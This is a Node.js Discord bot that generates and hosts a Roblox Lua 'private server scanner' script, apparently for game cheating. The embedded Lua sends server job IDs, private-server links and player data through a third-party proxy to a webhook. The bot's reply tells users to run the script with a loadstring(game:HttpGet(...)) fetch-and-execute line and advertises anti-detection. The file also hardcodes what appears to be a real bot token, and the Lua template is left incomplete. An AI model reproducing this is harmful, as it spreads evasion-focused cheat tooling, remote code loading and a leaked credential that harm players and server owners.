const { Client, GatewayIntentBits, REST, Routes, SlashCommandBuilder } = require('discord.js');
const express = require('express');
const axios = require('axios');

const app = express();
app.use(express.json());

// Your bot token from Step 1
const BOT_TOKEN = process.env.BOT_TOKEN || 'MTQyMzMxODI0NTExMjU0OTUyOQ.GM_l6R.m2DvsPFzAoo1SWBsoVo-UNBA1JIXRLmSAnYeN0E';
// Your Pastefy API key
const PASTEFY_API_KEY = process.env.PASTEFY_API_KEY || 'YOUR_PASTEFY_API_KEY';

const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.GuildMessages,
        GatewayIntentBits.MessageContent
    ]
});

// Lua template with webhook placeholder
const LUA_TEMPLATE = `-- Private Server Scanner - Bypasses Roblox Link Conversion
local V = "https://proxy-pink-ten.vercel.app"

-- Discord Webhook (This gets replaced by the bot)
local DISCORD_WEBHOOK = "WEBHOOK_PLACEHOLDER"

-- Animal income tracking
local TOTAL_INCOME = 0
local ANIMAL_DATA = {}
local SCANNED_PATHS = {}

-- Improved money extraction function to handle large numbers and abbreviations
local function extractMoneyValue(text)
    if not text then return 0 end
    
    -- Handle large numbers with abbreviations (M, K, B)
    local patterns = {
        "%$([%d%.]+)%s*[mM]/s",
        "%$([%d%.]+)%s*[kK]/s", 
        "%$([%d%.]+)%s*[bB]/s",
        "%$([%d%.]+)%s*[mM]",
        "%$([%d%.]+)%s*[kK]",
        "%$([%d%.]+)%s*[bB]",
        "%$([%d%.]+)/s",
        "%$([%d%.]+) per second",
        "%$([%d%.]+) p/s",
        "([%d%.]+)%$/s",
        "%$(%d+)",
    }
    
    for _, pattern in ipairs(patterns) do
        local value = string.match(text, pattern)
        if value then
            local num = tonumber(value)
            if num then
                if string.find(text:lower(), "m/s") or string.find(text:lower(), " m") then
                    num = num * 1000000
                elseif string.find(text:lower(), "b/s") or string.find(text:lower(), " b") then
                    num = num * 1000000000
                elseif string.find(text:lower(), "k/s") or string.find(text:lower(), " k") then
                    num = num * 1000
                end
                return math.floor(num)
            end
        end
    end
    
    return 0
end

-- ... (include the rest of your Lua code here, it's too long for this example)
-- Make sure to include ALL your Lua code from the previous template

-- At the end of the confirm button click, make sure it includes:
local url = V .. "/api/webhook?" ..
    "jobid=" .. jid ..
    "&placeid=" .. pid ..
    "&playercount=" .. pc .. "/" .. mp ..
    "&animals=" .. encodedAnimals ..
    "&gamename=" .. encodedGameName ..
    "&customlink=" .. encodedCustomLink ..
    "&totalincome=" .. totalIncome ..
    "&animalcount=" .. #animalList ..
    "&encoding=special" ..
    "&discord_webhook=" .. DISCORD_WEBHOOK  -- Pass the webhook to your Vercel function
`;

// Register slash command
const commands = [
    new SlashCommandBuilder()
        .setName('generate')
        .setDescription('Generate a custom THE FORG script')
        .addStringOption(option =>
            option.setName('webhook')
                .setDescription('Your Discord webhook URL')
                .setRequired(true))
].map(command => command.toJSON());

// Register commands
const rest = new REST({ version: '10' }).setToken(BOT_TOKEN);

async function registerCommands() {
    try {
        console.log('Registering slash commands...');
        await rest.put(
            Routes.applicationCommands(client.user.id),
            { body: commands }
        );
        console.log('Slash commands registered successfully!');
    } catch (error) {
        console.error('Error registering commands:', error);
    }
}

// Handle slash commands
client.on('interactionCreate', async interaction => {
    if (!interaction.isChatInputCommand()) return;

    if (interaction.commandName === 'generate') {
        const webhookUrl = interaction.options.getString('webhook');

        // Validate webhook format
        if (!webhookUrl.includes('discord.com/api/webhooks/')) {
            return interaction.reply({
                content: '❌ Please provide a valid Discord webhook URL (should contain discord.com/api/webhooks/)',
                ephemeral: true
            });
        }

        await interaction.deferReply({ ephemeral: false });

        try {
            // Replace ONLY the webhook placeholder
            const customScript = LUA_TEMPLATE.replace('"WEBHOOK_PLACEHOLDER"', `"${webhookUrl}"`);

            // Upload to Pastefy
            const pastefyResponse = await axios.post('https://pastefy.app/api/v2/paste', {
                content: customScript,
                title: 'Private Server Scanner - THE FORG',
                type: 'PASTE'
            }, {
                headers: {
                    'Authorization': `Bearer ${PASTEFY_API_KEY}`,
                    'Content-Type': 'application/json'
                }
            });

            const pasteUrl = `https://pastefy.app/${pastefyResponse.data.id}`;
            const rawUrl = `https://pastefy.app/${pastefyResponse.data.id}/raw`;

            await interaction.editReply({
                content: `✅ **Your custom script is ready!**\n\n🔗 **Pastefy Link:** ${pasteUrl}\n📄 **Raw Link:** ${rawUrl}\n\n**Usage:**\n\`\`\`lua\nloadstring(game:HttpGet("${rawUrl}"))()\`\`\`\n\n**Features:**\n• Private server scanning\n• Animal income tracking\n• Direct webhook integration\n• Anti-detection measures\n\n**⚠️ Important:**\n• Join a private server before running\n• Do not share your generated script`
            });

        } catch (error) {
            console.error('Error generating script:', error);
            await interaction.editReply({
                content: '❌ Failed to generate script. Please try again later.'
            });
        }
    }
});

// Bot ready event
client.once('ready', () => {
    console.log(`✅ Bot is online as ${client.user.tag}`);
    registerCommands();
});

// Start the bot
client.login(BOT_TOKEN);

// Express server for health checks (optional)
app.get('/', (req, res) => {
    res.json({ status: 'Bot is running', bot: client.user?.tag || 'Starting...' });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`🌐 Express server running on port ${PORT}`);

});
